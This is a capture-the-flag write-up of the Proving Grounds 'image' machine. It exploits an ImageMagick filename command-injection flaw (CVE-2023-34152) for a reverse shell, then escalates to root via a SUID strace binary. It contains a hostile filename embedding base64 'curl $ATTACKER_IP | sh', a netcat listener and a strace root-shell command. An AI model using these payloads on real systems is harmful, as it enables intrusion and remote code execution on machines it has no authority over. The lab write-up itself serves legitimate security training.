# image

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.207.178
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.2p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.41 ((Ubuntu)))

Browsed to `http://192.168.207.178` — identified as an image upload application running **ImageMagick Identifier**. Uploaded a test image, which returned:

```
File uploaded successfully.

Version: 6.9.6-4
```

This is possibly the version number of ImageMagick Identifier.

Searched online for ImageMagick Identifier version 6.9.6-4 vulnerabilities — found that it is affected by **CVE-2023-34152**, a remote code execution vulnerability. A proof-of-concept exploit script was located at [SudoIndividual/CVE-2023-34152](https://github.com/SudoIndividual/CVE-2023-34152).

Ran the exploit script to generate a malicious image:

```
python3 CVE-2023-34152.py 192.168.45.208 4444
Created by SudoIndividual (https://github.com/SudoIndividual)
PNG file (payload) have been created in current directory. Upload the payload to the server
Do you want to run netcat shell? [y/N]n
```

Uploaded the malicious image and caught the reverse shell with `penelope`:

```
www-data@image:/var/www/html$ whoami
www-data
```

Retrieved the `local.txt` flag:

```
www-data@image:/var/www/html$ find / -name local.txt 2>/dev/null
/var/www/local.txt
www-data@image:/var/www/html$ cat /var/www/local.txt
b083fe85e05b467ba11d301b934c4e93
```

### Alternative Initial Access — manual CVE-2023-34152 exploitation

Instead of running the automated PoC script, CVE-2023-34152 can be exploited manually through the image uploader. ImageMagick passes the filename of a processed image to a shell without sanitization, so the payload is placed directly in the name of the uploaded file. A placeholder PNG is renamed so the filename contains a backtick-wrapped, base64-encoded command, a second-stage payload is hosted on the attacker machine, and a listener is started. Uploading the renamed file through the web application triggers the injection when ImageMagick processes it — the filename is evaluated by the shell and the embedded command runs, returning a shell as `www-data`.

```
// Create a placeholder image and rename it with the base64-encoded payload
echo -ne 'test' > en.png

PAYLOAD=$(echo "curl http://$ATTACKER_IP:$ATTACKER_PORT/x | sh" | base64 -w 0)
cp en.png "|en\"\`echo $PAYLOAD | base64 -d | bash\`\".png"

// Host the second-stage payload and start a listener before uploading
nc -lvnp $ATTACKER_PORT
```

Credit: [The Husky Hacker — Image Writeup - Proving Grounds](https://hackindex.io/writeups/image)

## Privilege escalation

Uploaded `linpeas.sh` to the target for privilege escalation enumeration. Set up a Python HTTP server on the attacker machine:

```
# Host
python3 -m http.server 9001

ip a
inet 192.168.45.208/24

# Target
www-data@image:/var/www/html$ cd /tmp
www-data@image:/tmp$ which wget
/usr/bin/wget

www-data@image:/tmp$ wget http://192.168.45.208:9001/linux/enum/linpeas.sh
```

Ran `linpeas.sh`:

```
www-data@image:/tmp$ chmod +x linpeas.sh
www-data@image:/tmp$ ./linpeas.sh
```

Important findings from the output:

```
╔══════════╣ SUID - Check easy privesc, exploits and write perms (T1548.001)
...
-rwsr-sr-x 1 root root 1.6M Apr 16  2020 /usr/bin/strace
```

The output revealed that `/usr/bin/strace` has the SUID bit set and is owned by `root`. Gained a privileged shell using the SUID `strace` binary (per [GTFOBins](https://gtfobins.org/gtfobins/strace/#shell)):

```
www-data@image:/tmp$ strace -o /dev/null /bin/sh -p
# whoami
root
```

Retrieved the `proof.txt` flag:

```
# cd /root
# cat proof.txt
e07f68df568d40fbff3bfd51f3e47f77
```
